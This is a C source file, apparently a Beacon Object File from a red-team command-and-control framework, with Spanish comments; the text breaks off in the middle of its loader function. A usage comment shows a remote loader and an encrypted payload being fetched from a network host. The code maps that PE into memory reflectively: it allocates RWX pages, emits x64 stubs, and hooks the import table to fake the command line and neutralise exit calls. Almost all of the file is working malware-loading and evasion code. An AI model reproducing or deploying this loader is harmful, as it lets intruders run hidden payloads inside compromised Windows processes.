/*
 * This file is part of Black Basalt Beacon / LazyOwn.
 * SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0
 *
 * Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
 *
 * Licensed under the AGPLv3 plus the NOAI terms of the
 * AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI
 * License (AGPL-NOAI-1.0). See the LICENSE file in this
 * repository for the complete terms.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"
//=================================
// Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin
//=================================
// ================================
// IMPORTS DIRECTOS
// ================================
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;

// ================================
// TIPOS MANUALES
// ================================
typedef struct {
    LPVOID data;
    size_t len;
} DATA;

typedef struct _BASE_RELOCATION_ENTRY {
    WORD Offset : 12;
    WORD Type : 4;
} BASE_RELOCATION_ENTRY;

typedef LONG NTSTATUS;
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#endif

#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)

typedef struct _MODULEINFO {
    LPVOID lpBaseOfDll;
    DWORD SizeOfImage;
    LPVOID EntryPoint;
} MODULEINFO, *LPMODULEINFO;

typedef ULONG_PTR HCRYPTPROV;
typedef ULONG_PTR HCRYPTHASH;
typedef ULONG_PTR HCRYPTKEY;
typedef void* HINTERNET;
typedef WORD ALG_ID;
typedef WORD INTERNET_PORT;

#define PROV_RSA_AES 24
#define CRYPT_VERIFYCONTEXT 0xF0000000
#define CALG_SHA_256 0x0000800C
#define CALG_AES_256 0x00006610

#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_NO_REQUEST_DATA NULL

// ================================
// VARIABLES GLOBALES
// ================================
BOOL hijackCmdline = FALSE;
char* sz_masqCmd_Ansi = NULL;
wchar_t* sz_masqCmd_Widh = NULL;
wchar_t** poi_masqArgvW = NULL;
char** poi_masqArgvA = NULL;
int int_masqCmd_Argc = 0;

// Hooks persistentes: el COFFLoader libera las secciones del BOF al volver
// go(), así que el PE in-memory y su hilo no pueden apuntar al código/.data
// del COFF. Este bloque sobrevive en memoria VirtualAlloc del proceso.
static void *g_persist = NULL;
static void *g_hook_GetCommandLineA = NULL;
static void *g_hook_GetCommandLineW = NULL;
static void *g_hook_p_argv = NULL;
static void *g_hook_p_wargv = NULL;
static void *g_hook_p_argc = NULL;
static void *g_hook_getmainargs = NULL;
static void *g_hook_wgetmainargs = NULL;
static void *g_hook_exit = NULL;
static void *g_thread_entry = NULL;

static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key);

// ================================
// FUNCIONES AUXILIARES 
// ================================
static int my_stricmp(const char *s1, const char *s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

static void* my_memcpy(void* dst, const void* src, size_t len) {
    char* d = (char*)dst;
    const char* s = (const char*)src;
    while (len--) *d++ = *s++;
    return dst;
}

// ---- Tiny x64 code emitters for persistent stubs --------------------
static unsigned char* emit_mov_rax_imm64(unsigned char* p, unsigned long long v) {
    *p++ = 0x48; *p++ = 0xB8;
    my_memcpy(p, &v, 8);
    return p + 8;
}
static unsigned char* emit_ret(unsigned char* p) { *p++ = 0xC3; return p; }
static unsigned char* emit_mov_rcx_imm64(unsigned char* p, unsigned long long v) {
    *p++ = 0x48; *p++ = 0xB9;
    my_memcpy(p, &v, 8);
    return p + 8;
}
static unsigned char* emit_mov_rdx_imm64(unsigned char* p, unsigned long long v) {
    *p++ = 0x48; *p++ = 0xBA;
    my_memcpy(p, &v, 8);
    return p + 8;
}
static unsigned char* emit_mov_r8_imm64(unsigned char* p, unsigned long long v) {
    *p++ = 0x49; *p++ = 0xB8;
    my_memcpy(p, &v, 8);
    return p + 8;
}
static unsigned char* emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v) {
    *p++ = 0xC7; *p++ = 0x01;
    my_memcpy(p, &v, 4);
    return p + 4;
}
static unsigned char* emit_mov_ptr_rdx_rax(unsigned char* p) {
    *p++ = 0x48; *p++ = 0x89; *p++ = 0x02;
    return p;
}
static unsigned char* emit_xor_eax_eax(unsigned char* p) {
    *p++ = 0x31; *p++ = 0xC0;
    return p;
}
static unsigned char* emit_call_rax(unsigned char* p) {
    *p++ = 0xFF; *p++ = 0xD0;
    return p;
}

static unsigned char* persist_page(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD)) {
    if (!g_persist)
        g_persist = pVirtualAlloc_fn(NULL, 0x2000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    return (unsigned char*)g_persist;
}

// Allocate persistent copies of the command line + argv values and build
// position-fixed stubs. Called while the COFF sections are still alive.
static BOOL build_persistent_hooks(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
                                   void* exitThread) {
    unsigned char* base = persist_page(pVirtualAlloc_fn);
    if (!base) return FALSE;

    char* ansi = (char*)(base + 0x100);
    if (sz_masqCmd_Ansi) {
        int i = 0;
        while (sz_masqCmd_Ansi[i] && i < 0xFF) { ansi[i] = sz_masqCmd_Ansi[i]; i++; }
        ansi[i] = 0;
    } else {
        ansi[0] = 0;
    }

    // Data slots read by the __p___* hooks
    *(void**)(base + 0x00) = poi_masqArgvA;
    *(void**)(base + 0x08) = poi_masqArgvW;
    *(int*)(base + 0x10) = int_masqCmd_Argc;
    *(void**)(base + 0x18) = ansi;
    *(void**)(base + 0x20) = sz_masqCmd_Widh;

    unsigned char* p = base + 0x200;

    g_hook_GetCommandLineA = p;
    p = emit_mov_rax_imm64(p, (unsigned long long)ansi);
    p = emit_ret(p);

    g_hook_GetCommandLineW = p;
    p = emit_mov_rax_imm64(p, (unsigned long long)sz_masqCmd_Widh);
    p = emit_ret(p);

    g_hook_p_argv = p;
    p = emit_mov_rax_imm64(p, (unsigned long long)(base + 0x00));
    p = emit_ret(p);

    g_hook_p_wargv = p;
    p = emit_mov_rax_imm64(p, (unsigned long long)(base + 0x08));
    p = emit_ret(p);

    g_hook_p_argc = p;
    p = emit_mov_rax_imm64(p, (unsigned long long)(base + 0x10));
    p = emit_ret(p);

    g_hook_getmainargs = p;
    p = emit_mov_dword_rcx_imm32(p, (unsigned int)int_masqCmd_Argc);
    p = emit_mov_rax_imm64(p, (unsigned long long)poi_masqArgvA);
    p = emit_mov_ptr_rdx_rax(p);
    p = emit_xor_eax_eax(p);
    p = emit_ret(p);

    g_hook_wgetmainargs = p;
    p = emit_mov_dword_rcx_imm32(p, (unsigned int)int_masqCmd_Argc);
    p = emit_mov_rax_imm64(p, (unsigned long long)poi_masqArgvW);
    p = emit_mov_ptr_rdx_rax(p);
    p = emit_xor_eax_eax(p);
    p = emit_ret(p);

    g_hook_exit = p;
    *p++ = 0x48; *p++ = 0xC7; *p++ = 0xC1; *p++ = 0; *p++ = 0; *p++ = 0; *p++ = 0; // mov rcx, 0
    p = emit_mov_rax_imm64(p, (unsigned long long)exitThread);
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xEC; *p++ = 0x28; // sub rsp, 0x28
    p = emit_call_rax(p);
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xC4; *p++ = 0x28; // add rsp, 0x28
    p = emit_ret(p);

    g_thread_entry = NULL;
    return TRUE;
}

static void build_thread_trampoline(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
                                    unsigned long long entryPoint, unsigned long long imageBase) {
    unsigned char* base = persist_page(pVirtualAlloc_fn);
    if (!base) return;
    unsigned char* p = base + 0x800;
    // Call entryPoint(imageBase, DLL_PROCESS_ATTACH, NULL) then return.
    p = emit_mov_rcx_imm64(p, imageBase);
    p = emit_mov_rdx_imm64(p, 1);
    p = emit_mov_r8_imm64(p, 0);
    p = emit_mov_rax_imm64(p, entryPoint);
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xEC; *p++ = 0x28; // sub rsp, 0x28
    p = emit_call_rax(p);
    *p++ = 0x48; *p++ = 0x83; *p++ = 0xC4; *p++ = 0x28; // add rsp, 0x28
    p = emit_ret(p);
    g_thread_entry = base + 0x800;
}


static void my_strcpy(char* dst, const char* src) {
    while (*src) *dst++ = *src++;
    *dst = '\0';
}

static int my_atoi(const char* str) {
    int result = 0;
    while (*str >= '0' && *str <= '9') {
        result = result * 10 + (*str - '0');
        str++;
    }
    return result;
}

static void ParseArgs(const char* args, int alen,
                      char* host, int* port, char* pe, char* key)
{
    char buf[256] = {0};
    if (alen >= sizeof(buf)) alen = sizeof(buf)-1;
    my_memcpy(buf, args, alen);
    buf[alen] = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[ParseArgs] raw=%s\n", buf);

    int i = 0, h = 0, p = 0, f1 = 0, f2 = 0;

    // ---- IP ----
    while (buf[i] && buf[i] != ':' && h < 63) host[h++] = buf[i++];
    host[h] = 0;
    if (buf[i] != ':') return;
    i++;                       // salta ':'

    // ---- PORT ----
    while (buf[i] && buf[i] != '/' && p < 63) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *port = *port * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;                       // salta '/'

    // ---- PE ----
    f1 = 0;
    while (buf[i] && buf[i] != '/' && f1 < 63) pe[f1++] = buf[i++];
    pe[f1] = 0;
    if (buf[i] != '/') return;
    i++;                       // salta '/'

    // ---- KEY ----
    f2 = 0;
    while (buf[i] && f2 < 63) key[f2++] = buf[i++];
    key[f2] = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[ParseArgs] ok  -> %s:%d/%s/%s\n", host, *port, pe, key);
}

// ================================
// HOOKS
// ================================
LPWSTR hookGetCommandLineW() { return sz_masqCmd_Widh; }
LPSTR hookGetCommandLineA() { return sz_masqCmd_Ansi; }
char*** __cdecl hook__p___argv(void) { return &poi_masqArgvA; }
wchar_t*** __cdecl hook__p___wargv(void) { return &poi_masqArgvW; }
int* __cdecl hook__p___argc(void) { return &int_masqCmd_Argc; }

int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless) {
    *_Argc = int_masqCmd_Argc;
    *_Argv = poi_masqArgvW;
    return 0;
}

int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless) {
    *_Argc = int_masqCmd_Argc;
    *_Argv = poi_masqArgvA;
    return 0;
}

int __cdecl hookexit(int status) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) return 0;
    typedef void (WINAPI *pExitThread)(DWORD);
    pExitThread pExitThread_fn = (pExitThread)pGetProcAddress(hKernel32, "ExitThread");
    if (pExitThread_fn) pExitThread_fn(0);
    return 0;
}

void __stdcall hookExitProcess(UINT statuscode) {
    hookexit(0);
}

// ================================
// MASCARADA
// ================================
void masqueradeCmdline() {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) return;

    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef HLOCAL (WINAPI *pLocalAlloc)(UINT, SIZE_T);
    typedef HLOCAL (WINAPI *pLocalFree)(HLOCAL);
    typedef int (WINAPI *pWideCharToMultiByte)(UINT, DWORD, LPCWSTR, int, LPSTR, int, LPCSTR, LPSTR*);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pLocalAlloc pLocalAlloc_fn = (pLocalAlloc)pGetProcAddress(hKernel32, "LocalAlloc");
    pLocalFree pLocalFree_fn = (pLocalFree)pGetProcAddress(hKernel32, "LocalFree");
    pWideCharToMultiByte pWideCharToMultiByte_fn = (pWideCharToMultiByte)pGetProcAddress(hKernel32, "WideCharToMultiByte");

    if (!pMultiByteToWideChar_fn || !pLocalAlloc_fn || !pLocalFree_fn || !pWideCharToMultiByte_fn) return;

    // Resolver VirtualAlloc/Free
    typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);
    pVirtualAlloc pVirtualAlloc_fn = (pVirtualAlloc)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree pVirtualFree_fn = (pVirtualFree)pGetProcAddress(hKernel32, "VirtualFree");
    if (!pVirtualAlloc_fn || !pVirtualFree_fn) return;

    int required_size = pMultiByteToWideChar_fn(CP_UTF8, 0, sz_masqCmd_Ansi, -1, NULL, 0);
    if (required_size <= 0) return;

    sz_masqCmd_Widh = (wchar_t*)pVirtualAlloc_fn(NULL, (required_size + 1) * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!sz_masqCmd_Widh) return;

    if (pMultiByteToWideChar_fn(CP_UTF8, 0, sz_masqCmd_Ansi, -1, sz_masqCmd_Widh, required_size) == 0) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        sz_masqCmd_Widh = NULL;
        return;
    }

    HMODULE hShell32 = pLoadLibraryA("shell32.dll");
    if (!hShell32) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    typedef LPWSTR* (WINAPI *pCommandLineToArgvW)(LPCWSTR, int*);
    pCommandLineToArgvW pCommandLineToArgvW_fn = (pCommandLineToArgvW)pGetProcAddress(hShell32, "CommandLineToArgvW");
    if (!pCommandLineToArgvW_fn) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    poi_masqArgvW = pCommandLineToArgvW_fn(sz_masqCmd_Widh, &int_masqCmd_Argc);
    if (!poi_masqArgvW) {
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    int retval;
    int memsize = int_masqCmd_Argc * sizeof(LPSTR);
    for (int i = 0; i < int_masqCmd_Argc; ++i) {
        retval = pWideCharToMultiByte_fn(CP_UTF8, 0, poi_masqArgvW[i], -1, NULL, 0, NULL, NULL);
        if (retval <= 0) {
            pLocalFree_fn(poi_masqArgvW);
            pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
            return;
        }
        memsize += retval;
    }

    poi_masqArgvA = (LPSTR*)pLocalAlloc_fn(LMEM_FIXED, memsize);
    if (!poi_masqArgvA) {
        pLocalFree_fn(poi_masqArgvW);
        pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
        return;
    }

    int bufLen = memsize - int_masqCmd_Argc * sizeof(LPSTR);
    LPSTR buffer = ((LPSTR)poi_masqArgvA) + int_masqCmd_Argc * sizeof(LPSTR);
    for (int i = 0; i < int_masqCmd_Argc; ++i) {
        retval = pWideCharToMultiByte_fn(CP_UTF8, 0, poi_masqArgvW[i], -1, buffer, bufLen, NULL, NULL);
        if (retval <= 0) {
            pLocalFree_fn(poi_masqArgvW);
            pLocalFree_fn(poi_masqArgvA);
            pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);
            return;
        }
        poi_masqArgvA[i] = buffer;
        buffer += retval;
        bufLen -= retval;
    }

    hijackCmdline = TRUE;
}

// ================================
// PE UTILS (SIN CAMBIOS NECESARIOS)
// ================================
char* GetNTHeaders(char* pe_buffer) {
    if (!pe_buffer) return NULL;
    IMAGE_DOS_HEADER* idh = (IMAGE_DOS_HEADER*)pe_buffer;
    if (idh->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    const LONG kMaxOffset = 1024;
    LONG pe_offset = idh->e_lfanew;
    if (pe_offset > kMaxOffset) return NULL;
    IMAGE_NT_HEADERS32* inh = (IMAGE_NT_HEADERS32*)(pe_buffer + pe_offset);
    if (inh->Signature != IMAGE_NT_SIGNATURE) return NULL;
    return (char*)inh;
}

IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id) {
    if (dir_id >= IMAGE_NUMBEROF_DIRECTORY_ENTRIES) return NULL;
    char* nt_headers = GetNTHeaders((char*)pe_buffer);
    if (!nt_headers) return NULL;
    IMAGE_NT_HEADERS* nt_header = (IMAGE_NT_HEADERS*)nt_headers;
    IMAGE_DATA_DIRECTORY* peDir = &(nt_header->OptionalHeader.DataDirectory[dir_id]);
    if (peDir->VirtualAddress == 0) return NULL;
    return peDir;
}

BOOL RepairIAT(PVOID modulePtr) {
    IMAGE_DATA_DIRECTORY* importsDir = GetPEDirectory(modulePtr, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (!importsDir) return FALSE;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    size_t maxSize = importsDir->Size;
    size_t impAddr = importsDir->VirtualAddress;
    IMAGE_IMPORT_DESCRIPTOR* lib_desc = NULL;
    size_t parsedSize = 0;

    for (; parsedSize < maxSize; parsedSize += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        lib_desc = (IMAGE_IMPORT_DESCRIPTOR*)((char*)modulePtr + impAddr + parsedSize);
        if (lib_desc->OriginalFirstThunk == 0 && lib_desc->FirstThunk == 0) break;
        LPSTR lib_name = (LPSTR)((char*)modulePtr + lib_desc->Name);
        if (!lib_name) continue;

        size_t call_via = lib_desc->FirstThunk;
        size_t thunk_addr = lib_desc->OriginalFirstThunk ? lib_desc->OriginalFirstThunk : lib_desc->FirstThunk;
        if (!thunk_addr) continue;

        size_t offsetField = 0;
        size_t offsetThunk = 0;

        while (1) {
            IMAGE_THUNK_DATA* fieldThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + call_via + offsetField);
            IMAGE_THUNK_DATA* orginThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + thunk_addr + offsetThunk);

            if (orginThunk->u1.AddressOfData == 0) break;

            if (IMAGE_SNAP_BY_ORDINAL(orginThunk->u1.Ordinal)) {
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), (LPCSTR)IMAGE_ORDINAL(orginThunk->u1.Ordinal));
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            } else {
                PIMAGE_IMPORT_BY_NAME by_name = (PIMAGE_IMPORT_BY_NAME)((char*)modulePtr + orginThunk->u1.AddressOfData);
                if (!by_name) break;
                LPSTR func_name = (LPSTR)by_name->Name;
                if (!func_name) break;

                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), func_name);

                if (hijackCmdline && my_stricmp(func_name, "GetCommandLineA") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_GetCommandLineA;
                } else if (hijackCmdline && my_stricmp(func_name, "GetCommandLineW") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_GetCommandLineW;
                } else if (hijackCmdline && my_stricmp(func_name, "__wgetmainargs") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_wgetmainargs;
                } else if (hijackCmdline && my_stricmp(func_name, "__getmainargs") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_getmainargs;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___argv") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_p_argv;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___wargv") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_p_wargv;
                } else if (hijackCmdline && my_stricmp(func_name, "__p___argc") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_p_argc;
                } else if (hijackCmdline && (
                    my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
                    my_stricmp(func_name, "_exit") == 0 ||
                    my_stricmp(func_name, "quick_exit") == 0)) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_exit;
                } else if (hijackCmdline && my_stricmp(func_name, "ExitProcess") == 0) {
                    fieldThunk->u1.Function = (ULONG_PTR)g_hook_exit;
                } else {
                    fieldThunk->u1.Function = (ULONG_PTR)addr;
                }
            }

            if (fieldThunk->u1.Function == 0) break;

            offsetField += sizeof(IMAGE_THUNK_DATA);
            offsetThunk += sizeof(IMAGE_THUNK_DATA);
        }
    }
    return TRUE;
}

static DWORD section_protection(DWORD ch) {
    BOOL ex = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
    BOOL rd = (ch & IMAGE_SCN_MEM_READ) != 0;
    BOOL wr = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (ex) {
        if (wr) return PAGE_EXECUTE_READWRITE;
        if (rd) return PAGE_EXECUTE_READ;
        return PAGE_EXECUTE;
    }
    if (wr) return PAGE_READWRITE;
    if (rd) return PAGE_READONLY;
    return PAGE_NOACCESS;
}

static BOOL ApplyRelocations(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta) {
    if (!delta) return TRUE;
    IMAGE_DATA_DIRECTORY* relocDir = &ntHeader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!relocDir->VirtualAddress || !relocDir->Size) return TRUE;
    DWORD imgSize = ntHeader->OptionalHeader.SizeOfImage;
    if (relocDir->VirtualAddress > imgSize || relocDir->Size > imgSize - relocDir->VirtualAddress)
        return FALSE;
    BYTE* base = pImageBase + relocDir->VirtualAddress;
    DWORD off = 0;
    while (off + sizeof(IMAGE_BASE_RELOCATION) <= relocDir->Size) {
        IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)(base + off);
        if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
        DWORD entries = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        WORD* item = (WORD*)(block + 1);
        for (DWORD i = 0; i < entries; i++) {
            WORD type = item[i] >> 12;
            WORD rva = item[i] & 0x0FFF;
            ULONG_PTR target = (ULONG_PTR)block->VirtualAddress + rva;
            if (type == IMAGE_REL_BASED_DIR64) {
                if (target + sizeof(ULONG_PTR) > imgSize) continue;
                ULONG_PTR* ptr = (ULONG_PTR*)(pImageBase + target);
                *ptr = (ULONG_PTR)((BYTE*)*ptr + delta);
            } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                if (target + sizeof(DWORD) > imgSize) continue;
                DWORD* ptr = (DWORD*)(pImageBase + target);
                *ptr = (DWORD)(*ptr + (DWORD)delta);
            }
        }
        off += block->SizeOfBlock;
    }
    return TRUE;
}

void PELoader(char* data, DWORD datasize) {
    if (!data || datasize == 0) return;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo cargar kernel32.dll\n");
        return;
    }

    typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);
    typedef BOOL (WINAPI *pVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pCloseHandle)(HANDLE);

    pVirtualAlloc pVirtualAlloc_fn = (pVirtualAlloc)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree pVirtualFree_fn = (pVirtualFree)pGetProcAddress(hKernel32, "VirtualFree");
    pVirtualProtect pVirtualProtect_fn = (pVirtualProtect)pGetProcAddress(hKernel32, "VirtualProtect");
    pCreateThread pCreateThread_fn = (pCreateThread)pGetProcAddress(hKernel32, "CreateThread");
    pCloseHandle pCloseHandle_fn = (pCloseHandle)pGetProcAddress(hKernel32, "CloseHandle");

    if (!pVirtualAlloc_fn || !pVirtualFree_fn || !pVirtualProtect_fn ||
        !pCreateThread_fn || !pCloseHandle_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de kernel32\n");
        return;
    }

    IMAGE_NT_HEADERS* ntHeader = (IMAGE_NT_HEADERS*)GetNTHeaders(data);
    if (!ntHeader) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid PE header\n");
        return;
    }
    IMAGE_SECTION_HEADER* SectionHeaderArr = (IMAGE_SECTION_HEADER*)((char*)ntHeader + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + ntHeader->FileHeader.SizeOfOptionalHeader);

    // Stubs persistentes (el COFFLoader libera las secciones del BOF al volver go)
    masqueradeCmdline();
    void* exitThread = (void*)pGetProcAddress(hKernel32, "ExitThread");
    if (!build_persistent_hooks(pVirtualAlloc_fn, exitThread)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo reservar pagina persistente\n");
        return;
    }

    ULONG_PTR originalImageBase = ntHeader->OptionalHeader.ImageBase;
    IMAGE_DATA_DIRECTORY* relocDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    LPVOID preferAddr = (LPVOID)originalImageBase;

    HMODULE hNtdll = pLoadLibraryA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
        NtUnmapViewOfSection_t NtUnmapViewOfSection = (NtUnmapViewOfSection_t)pGetProcAddress(hNtdll, "NtUnmapViewOfSection");
        if (NtUnmapViewOfSection) {
            NtUnmapViewOfSection(NtCurrentProcess(), preferAddr);
        }
    }

    BYTE* pImageBase = (BYTE*)pVirtualAlloc_fn(preferAddr, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pImageBase && relocDir) {
        pImageBase = (BYTE*)pVirtualAlloc_fn(NULL, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!pImageBase) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualAlloc failed\n");
        return;
    }
    if ((LPVOID)pImageBase != preferAddr && !relocDir) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ImageBase occupied and no .reloc directory\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    ntHeader->OptionalHeader.ImageBase = (ULONG_PTR)pImageBase;
    my_memcpy(pImageBase, data, ntHeader->OptionalHeader.SizeOfHeaders);

    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        if (SectionHeaderArr[i].SizeOfRawData == 0) continue;
        unsigned long long raw_end = (unsigned long long)SectionHeaderArr[i].PointerToRawData + SectionHeaderArr[i].SizeOfRawData;
        if (raw_end > datasize) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Section %d exceeds file bounds\n", i);
            pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
            return;
        }
        my_memcpy(pImageBase + SectionHeaderArr[i].VirtualAddress,
               data + SectionHeaderArr[i].PointerToRawData,
               SectionHeaderArr[i].SizeOfRawData);
    }

    ULONG_PTR delta = (ULONG_PTR)pImageBase - originalImageBase;
    if (!ApplyRelocations(pImageBase, ntHeader, delta)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to apply relocations\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    if (!RepairIAT(pImageBase)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to repair IAT\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    ULONG_PTR entryRVA = ntHeader->OptionalHeader.AddressOfEntryPoint;
    if (entryRVA == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No entry point found\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }
    ULONG_PTR entryPoint = (ULONG_PTR)pImageBase + entryRVA;

    // Protecciones por seccion (ya no RWX global)
    DWORD imgSize = ntHeader->OptionalHeader.SizeOfImage;
